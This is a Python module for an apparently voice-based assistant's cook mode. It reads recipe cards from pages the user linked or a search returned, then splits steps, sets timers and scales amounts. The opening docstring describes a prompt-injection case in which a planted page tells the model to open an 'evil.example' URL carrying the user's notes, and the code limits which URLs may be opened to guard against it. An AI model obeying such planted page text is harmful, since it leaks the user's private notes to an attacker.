"""Recipes from the web for cook mode (cook.py, 2026-12-25): from a link he sends, or a search for a dish.

Most recipe sites carry a machine-readable copy of the recipe in the page (schema.org Recipe, as JSON-LD: it's what
search engines read). That copy is used as it is, so the amounts, steps and times are the site's own and the model
never retypes them: nothing to get wrong, and no wait while it writes ten steps out.

Which pages may be opened: links from his own messages, and pages a search here returned. Never a URL the model makes
up: a planted page could ask it to open "evil.example/?d=<his notes>" (missions._url_seen, same reason).
"""
from __future__ import annotations

import html
import json
import logging
import re
import time
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from urllib.parse import urljoin, urlparse

import requests

logger = logging.getLogger("thursday.voice.cook")

PAGE_BYTES = 4_000_000
PHOTO_BYTES = 6_000_000
PAGE_DEADLINE_S = 6.0      # one link he sent
SEARCH_READ = 10           # a search: this many pages at once, all it returns (about a third of recipe sites refuse a script)
READABLE = ("seriouseats.com", "simplyrecipes.com", "recipetineats.com", "bbcgoodfood.com")  # always a recipe card: a few places up
REFUSING = ("allrecipes.com", "bigoven.com")  # 403 to any program: tried, but never waited for
OWN = "THURSDAY's version, not from the web"  # the source of one she wrote herself: his screen shows it
SEARCH_DEADLINE_S = 4.0
BETTER_RANK_S = 0.5        # once one is readable, how long a higher-ranked page still gets
STEP_CHARS = 220           # readable from the stove; longer steps are split between sentences, never cut
MAX_STEPS = 60
MAX_NEEDS = 6
KNOWN = 24                 # recipes and links remembered (memory only)
PAGE_TEXT_CHARS = 6000

_known: dict[str, dict] = {}      # url -> recipe, oldest first
_his_links: dict[str, None] = {}  # links from his messages, oldest first
_URL = re.compile(r"https?://[^\s<>\"'\])}]+", re.I)


class NoRecipe(Exception):
    """Why there's no recipe, in words she can use; `page_text` when the page opened but has no recipe card. `offer`:
    she did look, and there's nothing to read, so she may offer her own version (not when she only has to ask him)."""

    def __init__(self, why: str, page_text: str = "", url: str = "", offer: bool = True):
        super().__init__(why)
        self.page_text, self.url, self.offer = page_text, url, offer


# ---- text ----
def _text(raw) -> str:
    """Plain text from a field that may carry tags and (often doubly) escaped entities."""
    s = html.unescape(html.unescape(str(raw or "")))
    s = re.sub(r"<(?:br|/p|/li|/div)\b[^>]*>", "\n", s, flags=re.I)
    s = re.sub(r"<[^>]+>", " ", s)
    s = re.sub(r"(?<=[a-z)])\.(?=[A-Z][a-z])", ". ", s)  # "for 5 mins.Add the garlic"
    return "\n".join(line for line in (" ".join(ln.split()) for ln in s.split("\n")) if line)


def _line(raw) -> str:
    return " ".join(_text(raw).split())


_FRACTIONS = ((0.125, "1/8"), (0.25, "1/4"), (1 / 3, "1/3"), (0.375, "3/8"), (0.5, "1/2"), (0.625, "5/8"), (2 / 3, "2/3"),
              (0.75, "3/4"), (0.875, "7/8"))


def _fraction(m: re.Match) -> str:
    """"0.33333334326744 cup" (some sites) is "1/3 cup"."""
    whole, part = divmod(float(m[0]), 1)
    near = min(_FRACTIONS, key=lambda f: abs(f[0] - part))
    if abs(near[0] - part) > 0.02:
        return f"{float(m[0]):g}" if part else str(int(whole))
    return f"{int(whole)} {near[1]}" if whole else near[1]


def _ingredient(raw) -> str:
    s = re.sub(r"\s*\(+\s*(?:see\s+)?notes?\s*\d*\s*\)+|(?<=\w)\*+", "", _line(raw), flags=re.I)  # "garam masala ((Note 1))"
    s = re.sub(r"\s+([,)])", r"\1", re.sub(r"\(\s*[,;]?\s*", "(", s))
    return re.sub(r"\b\d*\.\d{3,}\b", _fraction, s).strip()[:160]


_ABBREV = re.compile(r"(?:\b(?:approx|tbsp|tsp|oz|lb|lbs|no|vs|e\.g|i\.e))\.$", re.I)


def _sentences(text: str) -> list[str]:
    out: list[str] = []
    for part in re.split(r"(?<=[.!?])[\"')\]]*\s+(?=[\"'(\[]?[A-Z0-9])", text):
        if out and _ABBREV.search(out[-1]):
            out[-1] += " " + part
        elif part.strip():
            out.append(part.strip())
    return out


# ---- a step's timer ----
_WORDS = {"a": 1, "an": 1, "one": 1, "two": 2, "three": 3, "four": 4, "five": 5, "six": 6, "seven": 7, "eight": 8,
          "nine": 9, "ten": 10, "twelve": 12, "fifteen": 15, "twenty": 20, "thirty": 30, "forty": 40, "forty-five": 45,
          "sixty": 60}
_GLYPHS = {"½": .5, "¼": .25, "¾": .75, "⅓": 1 / 3, "⅔": 2 / 3}
_NUM = (r"(?:\d+\s+\d/\d|\d/\d|\d+(?:\.\d+)?\s?[½¼¾⅓⅔]?|[½¼¾⅓⅔]|\b(?:"
        + "|".join(sorted(_WORDS, key=len, reverse=True)) + r")\b)")
_TIME = re.compile(rf"(?P<n>{_NUM})(?:\s*(?:-|–|—|to|or)\s*{_NUM})?[\s-]*(?:(?:more|full|additional)\s+)?"
                   r"(?P<unit>hours?|hrs?|minutes?|mins?|seconds?|secs?)\b", re.I)
_AND_A_HALF = re.compile(r"\s+and\s+a\s+half\b", re.I)
_NOT_BEFORE = re.compile(r"\b(?:every|last|final)\s+(?:few\s+)?$", re.I)     # "stir every 5 minutes"
_NOT_AFTER = re.compile(r"\s*(?:ahead|in advance|beforehand|before)\b", re.I)  # "take it out 30 minutes before"


def _number(s: str) -> float:
    s = s.strip().lower()
    if s in _WORDS:
        return _WORDS[s]
    total = 0.0
    for glyph, v in _GLYPHS.items():
        if glyph in s:
            total, s = total + v, s.replace(glyph, " ")
    for part in s.split():
        a, _, b = part.partition("/")
        total += float(a) / float(b) if b and float(b) else float(a)
    return total


def timer_minutes(text: str) -> float:
    """The first wait in a step, in minutes; of "8 to 10 minutes" the 8, so he looks before it's overdone. 0 = none."""
    text = re.sub(r"\bhalf\s+an?\s+hour\b", "30 minutes", text, flags=re.I)
    found = list(_TIME.finditer(text))
    for i, m in enumerate(found):
        if _NOT_BEFORE.search(text[:m.start()]) or _NOT_AFTER.match(text, m.end()):
            continue
        unit, minutes = m["unit"].lower(), _number(m["n"])
        if unit.startswith("h"):
            if _AND_A_HALF.match(text, m.end()):
                minutes += .5
            minutes *= 60
            after = found[i + 1] if i + 1 < len(found) else None  # "1 hour 30 minutes"
            if after and after["unit"].lower().startswith("m") and re.fullmatch(r"[\s,]*(?:and\s+)?", text[m.end():after.start()]):
                minutes += _number(after["n"])
        elif unit.startswith("s"):
            minutes /= 60
        if .5 <= minutes <= 12 * 60:
            return round(minutes, 2)
    return 0


def split_step(text: str, limit: int = STEP_CHARS) -> list[str]:
    """One step as pieces he can read and time: whole sentences, up to `limit` characters, one timer in each."""
    pieces: list[str] = []
    timed = False
    for s in _sentences(" ".join(text.split())):
        has_time = bool(timer_minutes(s))
        if pieces and len(pieces[-1]) + 1 + len(s) <= limit and not (timed and has_time):
            pieces[-1] += " " + s
            timed = timed or has_time
        else:
            pieces.append(s)
            timed = has_time
    return pieces


# ---- what a step needs ----
_DROP = set("""cup cups tablespoon tablespoons tbsp tbsps tbs teaspoon teaspoons tsp tsps gram grams g kg ml l liter litre
ounce ounces oz pound pounds lb lbs clove cloves can cans tin tins jar pack packet package bunch handful pinch dash sprig
sprigs stick sticks slice slices piece pieces head heads inch cm large small medium big fresh freshly dried ground
chopped minced diced sliced grated shredded crushed cracked coarse coarsely fine finely roughly thinly melted softened
cooked uncooked raw ripe whole boneless skinless skin bone lean extra virgin unsalted salted organic good quality
optional about approximately plus more extra each of a an the and with into your some few heaped level rounded cold warm hot
room temperature thigh thighs breast breasts fillet fillets wing wings drumstick drumsticks leg legs mince minced steak
steaks shoulder tenderloin tenderloins""".split())
_ALSO_VERBS = re.compile(r"\b(?:butter|flour|salt|oil|cream|water)\s+(?=(?:the|a|an|your|and\s+flour)\b)")
_VAGUE = {"pepper", "cream", "water"}  # "salt and pepper" isn't the red bell pepper


_KIND = {"cheese", "leaf", "noodle", "bean", "bread"}  # "feta cheese" is "the feta" in a step


def _no_brackets(line: str) -> str:
    while (short := re.sub(r"\s*\([^()]*\)", "", line)) != line:
        line = short
    return line.replace("(", "").replace(")", "").strip(" ,")


def _short(line: str) -> str:
    """An ingredient for the step's chip: the amount and the thing, with its preparation if that fits."""
    line = _no_brackets(line)
    return line if len(line) <= 60 else line.split(",")[0][:60].rsplit(" ", 1)[0] if len(line.split(",")[0]) > 60 else line.split(",")[0]


def _stem(w: str) -> str:
    if w.endswith("ies") and len(w) > 4:
        return w[:-3] + "y"
    if w.endswith("ves") and w not in ("olives", "chives", "endives"):
        return w[:-3] + "f"
    if w.endswith("oes"):
        return w[:-2]
    return w[:-1] if w.endswith("s") and not w.endswith("ss") and len(w) > 3 else w


def _names(ingredient: str) -> list[str]:
    """"800 g chicken thighs, diced" -> ["chicken"]; "2 tbsp olive oil" -> ["olive", "oil"]. The last is what it is."""
    s = _no_brackets(ingredient.lower()).split(",")[0]
    s = re.split(r"\s(?:or|for|to|from|in|cut|at|such as)\s", s)[0]
    words = [_stem(w) for w in re.findall(r"[a-zà-ÿ]+", s) if w not in _DROP and len(w) > 1]
    return words[:-1] if len(words) > 1 and words[-1] in _KIND else words


def add_needs(steps: list[dict], ingredients: list[str]) -> None:
    """Each ingredient, with its amount, on the step that first names it. When it isn't clear which one a step means
    (two oils, one line listed twice) it's left out: a missing amount is better than a wrong one."""
    named = [(line, _names(line)) for line in ingredients]
    named = [(line, words) for line, words in named if words]
    heads = {words[-1] for _, words in named}
    used: set[int] = set()
    for step in steps:
        tokens = [_stem(t) for t in re.findall(r"[a-zà-ÿ]+|[^\sa-zà-ÿ]", _ALSO_VERBS.sub(" ", step["text"].lower()))]
        present = set(tokens)
        # "chicken" in "chicken stock" is the stock.
        there = {t for t, after in zip(tokens, [*tokens[1:], ""]) if t in heads and not (after in heads and after != t)}
        needs = []
        for i, (line, words) in enumerate(named):
            if i in used or words[-1] not in there:
                continue
            same = [w for _, w in named if w[-1] == words[-1]]
            told_apart = any(w in present for w in words[:-1])
            if same.count(words) > 1 or (len(words) > 1 and not told_apart and (len(same) > 1 or words[-1] in _VAGUE)):
                continue
            if len(words) == 1 and len(same) > 1 and any(q in present for w in same for q in w[:-1]):
                continue  # "bell pepper" in the text: not the plain pepper
            used.add(i)
            needs.append(_short(line))
        if len(needs) > MAX_NEEDS:
            needs = [*needs[:MAX_NEEDS], f"+{len(needs) - MAX_NEEDS} more"]
        step["needs"] = " · ".join(needs)


# ---- more or fewer servings ----
_UNIT_WORDS = (r"cups?|tablespoons?|teaspoons?|tbsps?|tsps?|tbs|grams?|kilograms?|g|kg|ml|millilit(?:er|re)s?|cl|l|lit(?:er|re)s?|"
               r"oz|ounces?|lbs?|pounds?|pints?|quarts?")
_QTY = r"(?:\d+\s+\d/\d|\d+/\d+|\d+(?:\.\d+)?(?:\s?[½¼¾⅓⅔⅛])?|[½¼¾⅓⅔⅛])"
_AMOUNT = re.compile(rf"(?P<a>{_QTY})(?:(?P<to>\s*(?:-|–|to)\s*)(?P<b>{_QTY}))?(?P<unit>\s*(?:{_UNIT_WORDS})\b)?", re.I)
_COUNTED = {"cup": "cups", "tablespoon": "tablespoons", "teaspoon": "teaspoons", "pound": "pounds", "ounce": "ounces", "pint": "pints",
            "quart": "quarts", "clove": "cloves", "can": "cans", "tin": "tins", "stick": "sticks", "slice": "slices", "egg": "eggs",
            "onion": "onions", "carrot": "carrots", "breast": "breasts", "thigh": "thighs", "fillet": "fillets",
            "potato": "potatoes", "tomato": "tomatoes", "pepper": "peppers", "shallot": "shallots", "leaf": "leaves", "lemon": "lemons", "lime": "limes", "sprig": "sprigs", "box": "boxes", "pack": "packs", "jar": "jars", "bunch": "bunches", "head": "heads"}
_ONE = {v: k for k, v in _COUNTED.items()}
_GLYPHS["⅛"] = .125


def _quantity(value: float, unit: str) -> str:
    """An amount as a cook would measure it: grams whole, cups and eggs in fractions."""
    unit = unit.strip().lower()
    if unit in ("g", "ml", "gram", "grams") and value >= 10:
        return str(int(5 * round(value / 5)) if value >= 100 else round(value))
    if unit in ("kg", "l", "cl", "g", "ml") or unit.startswith(("kilo", "lit", "milli", "gram")):
        return f"{round(value, 2):g}"
    whole, part = divmod(value, 1)
    near, name = min(((0, ""), *_FRACTIONS, (1, "")), key=lambda f: abs(f[0] - part))
    whole = int(whole + (near == 1))
    return " ".join(x for x in (str(whole) if whole else "", name) if x) or "1/8"


def _scaled(m: re.Match, factor: float) -> str:
    unit = m["unit"] or ""
    values = [_number(m[k]) * factor for k in ("a", "b") if m[k]]
    amounts = [_quantity(v, unit) for v in values]
    return (" to " if any(" " in a for a in amounts) else m["to"] or "").join(amounts) + unit


def scale(line: str, factor: float) -> str:
    """An ingredient line for more or fewer servings: the amount it opens with, and the same amount in other units ("1.5
    lb / 750 g", "1 cup (240 ml)"). A pack's size stays ("2 (400 g) tins", "2 x 400g tins"), and so do cutting sizes."""
    lead = re.match(r"\s*(?:about|around|approx\.?|heaping|heaped|scant|generous)?\s*", line, re.I).end()
    m = _AMOUNT.match(line, lead)
    if factor == 1 or not m:
        return line
    top = _number(m["b"] or m["a"]) * factor
    unit = (m["unit"] or "").strip().lower()
    for units, least, smaller, per in ((("cup", "cups"), .25, "tablespoons", 16), (("tbsp", "tbsps", "tbs", "tablespoon", "tablespoons"), .5, "teaspoons", 3)):
        if unit in units and top < least - .01:  # half of 1/3 cup isn't a cup anyone has: 2 2/3 tablespoons
            return f"{line[:lead]}{_quantity(top * per, smaller)} {smaller if top * per > 1 else smaller[:-1]}{re.sub(r'^ *[(][^()]*[)]', '', line[m.end():])}"
    out, rest = line[:lead] + _scaled(m, factor), line[m.end():]
    if same := re.match(r"\s*/\s*", rest):
        if other := _AMOUNT.match(rest, same.end()):
            if other["unit"]:
                out, rest = out + same[0] + _scaled(other, factor), rest[other.end():]
    paren = re.search(r"\s*\(([^()]*)\)", rest)
    if paren and re.search(r"\d", paren[1]) and not re.search(r"\beach\b", paren[1], re.I):
        if m["unit"]:  # the same amount in other units
            rest = rest[:paren.start()] + re.sub(_AMOUNT, lambda x: _scaled(x, factor) if x["unit"] else x[0], paren[0]) + rest[paren.end():]
        elif paren.start() > 0 and re.search(rf"\d\s*(?:{_UNIT_WORDS})\b", paren[1], re.I):
            rest = rest[:paren.start()] + rest[paren.end():]  # "2 breasts (500 g)": of all of them, or of one? Better gone

    def number(word: re.Match) -> str:
        w = word[0].lower()
        return (_ONE.get(w) or w) if top <= 1 else (_COUNTED.get(w) or w)
    if m["unit"]:
        head = out[:len(out) - len(m["unit"])] if out.endswith(m["unit"]) else None
        if head is not None:
            out = head + re.sub(r"[a-z]+$", number, m["unit"], flags=re.I)
    elif not re.match(r"\s*x\s*\d", rest, re.I):
        pack = re.match(r"\s*\([^()]*\)", rest)  # "2 (14-ounce) cans"
        at = pack.end() if pack else 0
        named, comma, after = rest[at:].partition(",")
        rest = rest[:at] + re.sub(r"\b(?:" + "|".join([*_COUNTED, *_ONE]) + r")\b", number, named, count=1) + comma + after
    return out + rest


def servings_number(text: str) -> tuple[int, str]:
    """"3 - 4 servings" -> (4, "servings"); "8 turkey burgers" -> (8, "turkey burgers"); (0, "") when it doesn't say."""
    m = re.search(r"(\d{1,3})(?:\s*(?:-|–|to)\s*(\d{1,3}))?\s*([a-z][a-z -]*)?", text or "", re.I)
    n = int(m[2] or m[1]) if m else 0
    if not 1 <= n <= 100:
        return 0, ""
    what = " ".join((m[3] or "servings").split()).lower()
    return n, "servings" if what in ("serving", "people", "person", "portions") else what[:24]


MEASURED = re.compile(rf"(?:{_QTY})\s*(?:{_UNIT_WORDS})\b", re.I)  # an amount inside a step's own words


# ---- a timer's name ----
_COOKING = {"marinate": "marinade", "simmer": "simmer", "bake": "oven", "roast": "oven", "broil": "broiler", "grill": "grill", "boil": "boiling",
            "fry": "frying", "sauté": "frying", "saute": "frying", "rest": "resting", "chill": "chilling", "refrigerate": "chilling",
            "freeze": "freezer", "steam": "steaming", "rise": "dough", "prove": "dough", "proof": "dough", "soak": "soaking", "toast": "toasting"}


def timer_names(step: str, ingredients: list[str], title: str = "") -> list[str]:
    """Every name a step's timer can go by, the best first: "chicken", "simmering", "chicken simmering", the dish."""
    sentence = next((s for s in _sentences(step) if timer_minutes(s)), step)
    words = [_stem(w) for w in re.findall(r"[a-zà-ÿ]+", _ALSO_VERBS.sub(" ", sentence.lower()))]
    heads = {n[-1] for line in ingredients if (n := _names(line))} - {"salt", "pepper", "water", "oil", "sugar"}
    food = next((w for w, after in zip(words, [*words[1:], ""]) if w in heads and after not in heads), "")
    doing = next((name for w in words for verb, name in _COOKING.items() if w in (verb, _stem(verb))), "")
    dish = title.lower().split()
    dish = " ".join([*dish[:-1], _stem(dish[-1])][-3 if len(dish) <= 3 else -2:]) if dish else ""
    return [name for name in dict.fromkeys((food, doing, f"{food} {doing}".strip(), dish)) if name]


def timer_name(step: str, ingredients: list[str], title: str = "", taken: set[str] = frozenset()) -> str:
    """What a step's timer is for, so two running at once can be told apart."""
    names = timer_names(step, ingredients, title)
    return next((n for n in names if n not in taken), names[0] if names else "")


def about(label: str, *texts: str) -> bool:
    """Every word of a timer's label is in what's being cooked ("chili", "the beans"), or is a word for cooking."""
    said = {_stem(w) for w in re.findall(r"[a-zà-ÿ]+", label.lower())} - {"the", "my", "for", "timer", "cook", "cooking", "recipe", "step", "food"}
    return said <= {_stem(w) for t in texts for w in re.findall(r"[a-zà-ÿ]+", t.lower())}


# ---- reading a page's recipe card ----
def _is_type(o: dict, name: str) -> bool:
    t = o.get("@type")
    return name in (t if isinstance(t, list) else [t])


def _find_card(o, depth: int = 0) -> dict | None:
    if depth > 6:
        return None
    if isinstance(o, list):
        return next((r for x in o if (r := _find_card(x, depth + 1))), None)
    if isinstance(o, dict):
        if _is_type(o, "Recipe"):
            return o
        return next((r for k in ("@graph", "mainEntity", "mainEntityOfPage") if (r := _find_card(o.get(k), depth + 1))), None)
    return None


def _instructions(raw) -> list[str]:
    out: list[str] = []
    items = raw if isinstance(raw, list) else [raw]
    sections = sum(isinstance(s, dict) and _is_type(s, "HowToSection") for s in items)
    for s in items:
        if isinstance(s, str):
            out += _text(s).split("\n")
        elif isinstance(s, dict):
            inner = _instructions(s["itemListElement"]) if s.get("itemListElement") else []
            name = _line(s.get("name"))
            if inner and sections > 1 and _is_type(s, "HowToSection") and 0 < len(name) <= 40:
                inner[0] = f"{name.rstrip(':.')}: {inner[0]}"
            out += inner or [_line(s.get("text")) or name]
    return [t for t in (re.sub(r"^(?:step\s*)?\d+\s*[.):]\s+", "", t, flags=re.I).strip() for t in out) if t]


def _iso_minutes(raw) -> int:
    m = re.fullmatch(r"P(?:(\d+)D)?(?:T(?:(\d+)H)?(?:(\d+)M)?(?:[\d.]+S)?)?", str(raw or "").strip())
    return int(m[1] or 0) * 1440 + int(m[2] or 0) * 60 + int(m[3] or 0) if m else 0


def _servings(raw) -> str:
    options = [_line(x) for x in (raw if isinstance(raw, list) else [raw]) if x]
    best = max((o for o in options if re.search(r"\d", o)), key=len, default="")
    return f"{best} servings" if best and not re.search(r"[a-z]{3}", best, re.I) else best[:60]


def _title(raw) -> str:
    """"The Best Easy Butter Chicken Recipe" is "Butter Chicken": it names the timer and she says it aloud."""
    title = _line(raw)
    short = re.sub(r"^(?:(?:the|my|our|best|ever|easy|quick|simple|perfect|homemade|classic|ultimate)\s+)+", "", title, flags=re.I)
    short = re.sub(r"\s+recipe$", "", re.split(r"\s+[|–—]\s+|\s+\(", short)[0], flags=re.I).strip()
    return (short[:1].upper() + short[1:] if short else title or "The recipe")[:60]


def _photo(raw, url: str) -> str:
    """The dish's photo: a card lists one, or several shapes of it."""
    for x in raw if isinstance(raw, list) else [raw]:
        link = (x.get("url") or x.get("contentUrl")) if isinstance(x, dict) else x
        link = link[0] if isinstance(link, list) and link else link
        if isinstance(link, str) and link.strip() and (full := urljoin(url, link.strip())).startswith(("https://", "http://")):
            return full
    return ""


def parse(page: str, url: str) -> dict | None:
    """The page's recipe card as a recipe, or None when it has none (or one without real steps)."""
    for block in re.findall(r"<script[^>]*application/ld\+json[^>]*>(.*?)</script>", page, re.S | re.I):
        try:
            card = _find_card(json.loads(block.strip(), strict=False))
        except (ValueError, RecursionError):
            continue
        if not card:
            continue
        pieces = [p for t in _instructions(card.get("recipeInstructions") or []) for p in split_step(t)]
        steps = [{"text": p, "needs": "", "minutes": timer_minutes(p)} for p in pieces][:MAX_STEPS]
        listed = card.get("recipeIngredient") or card.get("ingredients") or []
        ingredients = [i for i in map(_ingredient, [listed] if isinstance(listed, str) else listed) if i][:60]
        if len(steps) < 2 or not ingredients:
            continue
        add_needs(steps, ingredients)
        total = _iso_minutes(card.get("totalTime")) or _iso_minutes(card.get("prepTime")) + _iso_minutes(card.get("cookTime"))
        return {"title": _title(card.get("name")), "url": url, "source": (urlparse(url).hostname or "").removeprefix("www."),
                "servings": _servings(card.get("recipeYield")), "total_minutes": total, "ingredients": ingredients,
                "photo": _photo(card.get("image"), url), "steps": steps, "cut_short": len(pieces) > MAX_STEPS}
    return None


# ---- the web ----
def _open(url: str, deadline_s: float, want: str, limit: int) -> tuple[str, bytes, str]:
    """(final url, bytes, charset) of something on the public web whose type contains `want`. Redirects by hand, so each
    hop gets the public-web check."""
    from missions import _public
    from tools import _PAGE_HEADERS
    end = time.monotonic() + deadline_s
    for _ in range(4):
        if not _public(url):
            raise NoRecipe("that isn't a public web page")
        resp = requests.get(url, headers=_PAGE_HEADERS, timeout=max(.5, end - time.monotonic()), allow_redirects=False, stream=True)
        if not resp.is_redirect:
            break
        url = urljoin(url, resp.headers.get("location", ""))
        resp.close()
    else:
        raise NoRecipe("the link redirects too many times")
    try:
        if not resp.ok:
            raise NoRecipe("the site refuses to be read by a program" if resp.status_code in (401, 402, 403, 429)
                           else f"the page didn't open (error {resp.status_code})")
        kind = resp.headers.get("content-type", "").lower()
        if want not in kind:
            raise NoRecipe("the link isn't a web page" if want == "html" else "it isn't a picture")
        body = b""
        for chunk in resp.iter_content(65536):
            body += chunk
            if len(body) >= limit:
                break
            if time.monotonic() > end:
                raise NoRecipe("the site is too slow")
    finally:
        resp.close()
    # requests assumes Latin-1 when a site doesn't say; they're UTF-8 ("½" came out as "Â½").
    return url, body, resp.encoding if "charset" in kind and resp.encoding else "utf-8"


def fetch_photo(url: str) -> tuple[bytes, str] | None:
    """The dish's photo and its type, through this server: his phone never contacts the recipe's site for it."""
    from attachments import _image_kind
    try:
        _, raw, _ = _open(url, PAGE_DEADLINE_S, "image/", PHOTO_BYTES)
    except (NoRecipe, requests.RequestException):
        return None
    kind = _image_kind(raw)
    return (raw, kind[1]) if kind and len(raw) < PHOTO_BYTES else None  # a cut-off picture is no picture


def _fetch(url: str, deadline_s: float) -> tuple[str, str]:
    """(final url, html) of a public web page."""
    url, body, charset = _open(url, deadline_s, "html", PAGE_BYTES)
    try:
        return url, body.decode(charset, errors="replace")
    except LookupError:
        return url, body.decode("utf-8", errors="replace")


def _remember(store: dict, key: str, value) -> None:
    store.pop(key, None)
    store[key] = value
    while len(store) > KNOWN:
        store.pop(next(iter(store)), None)


def heard(text: str) -> None:
    """His message: the links in it are ones he chose, so they may be opened (now or a few turns later)."""
    for m in _URL.findall(text or ""):
        _remember(_his_links, m.rstrip(".,;:!?"), None)


def _page_text(page: str, url: str) -> str:
    try:
        import trafilatura
        return (trafilatura.extract(page, url=url) or "")[:PAGE_TEXT_CHARS]
    except Exception:
        return ""


def _read(url: str, deadline_s: float) -> dict:
    if url in _known:
        return _known[url]
    try:
        final, page = _fetch(url, deadline_s)
    except requests.RequestException as exc:
        logger.info("recipe: %s: %s", urlparse(url).hostname, type(exc).__name__)
        raise NoRecipe("the site didn't answer") from None
    if recipe := parse(page, final):
        return recipe
    raise NoRecipe("the page has no recipe card", page, final)


def from_link(url: str) -> dict:
    """The recipe at a link he sent (or one found here before)."""
    url = url.strip().rstrip(".,;:!?")
    if url not in _known and url not in _his_links:
        # The model copies long links badly: when he sent just one to that site, that's the one he means.
        same = [u for u in _his_links if urlparse(u).hostname == urlparse(url).hostname]
        if len(same) != 1:
            raise NoRecipe("you can only open a link he sent himself; ask him to paste it, or search by the dish's name", offer=False)
        url = same[0]
    try:
        recipe = _read(url, PAGE_DEADLINE_S)
    except NoRecipe as exc:
        if exc.page_text:
            raise NoRecipe(str(exc), _page_text(exc.page_text, exc.url), exc.url) from None
        raise
    _remember(_known, url, recipe)
    return recipe


def _rank(urls: list[str]) -> list[str]:
    """The search's order, with the sites that always have a recipe card a few places up and the ones that refuse last."""
    def place(i_url):
        i, host = i_url[0], (urlparse(i_url[1]).hostname or "")
        on = lambda sites: any(host == s or host.endswith("." + s) for s in sites)
        return i - 3.5 if on(READABLE) else i + len(urls) if on(REFUSING) else i
    return [u for _, u in sorted(enumerate(urls), key=place)]


def search(dish: str, skip: set[str] = frozenset()) -> list[dict]:
    """Readable recipes for a dish, the best first. Pages are read at once; a slow or refusing site is passed over."""
    from tools import web_search
    dish = " ".join(dish.split())[:120]
    if not dish:
        raise NoRecipe("say which dish", offer=False)
    started = time.monotonic()
    query = dish if re.search(r"\brecipes?\b", dish, re.I) else f"{dish} recipe"
    found = web_search({"query": query, "max_results": 10, "read_pages": False})
    if not found.ok:
        raise NoRecipe("the web search isn't working right now" if found.error != "no_results" else "the search found nothing")
    urls = _rank([r["url"] for r in found.data["results"] if r["url"] not in skip])[:SEARCH_READ]
    searched = time.monotonic()
    pool = ThreadPoolExecutor(max_workers=SEARCH_READ)
    jobs = {pool.submit(_read, u, SEARCH_DEADLINE_S): i for i, u in enumerate(urls)}
    wanted = {_stem(w) for w in re.findall(r"[a-z]+", dish.lower()) if w not in _DROP and len(w) > 2 and w not in ("recipe", "recipes")}
    good: dict[int, dict] = {}
    end, waiting = searched + SEARCH_DEADLINE_S, set(jobs)
    while waiting and (left := end - time.monotonic()) > 0:
        done, waiting = wait(waiting, timeout=left, return_when=FIRST_COMPLETED)
        for job in done:
            try:
                recipe = job.result()
            except Exception as exc:
                logger.info("recipe: passed over %s (%s)", urlparse(urls[jobs[job]]).hostname, exc)
                continue
            words = {_stem(w) for w in re.findall(r"[a-z]+", " ".join([recipe["title"], recipe["url"], *recipe["ingredients"]]).lower())}
            if not wanted or wanted & words:
                good[jobs[job]] = recipe
        if good:
            if not any(jobs[j] < min(good) for j in waiting):
                break
            end = min(end, time.monotonic() + BETTER_RANK_S)
    pool.shutdown(wait=False, cancel_futures=True)
    logger.info("recipe: %r: %d of %d pages readable (search %d ms, pages %d ms)", dish, len(good), len(urls),
                (searched - started) * 1000, (time.monotonic() - searched) * 1000)
    if not good:
        raise NoRecipe("none of the sites it found could be read")
    recipes = [good[i] for i in sorted(good)]
    for r in reversed(recipes):
        _remember(_known, r["url"], r)
    return recipes


def known(name: str) -> dict | None:
    """A recipe found earlier, by its title or its site ("the BBC Good Food one")."""
    want = re.sub(r"[^a-z0-9]", "", name.lower())
    for r in reversed(list(_known.values())):
        if want and want in (re.sub(r"[^a-z0-9]", "", r["title"].lower()), re.sub(r"[^a-z0-9]", "", r["source"].rsplit(".", 1)[0])):
            return r
    return None
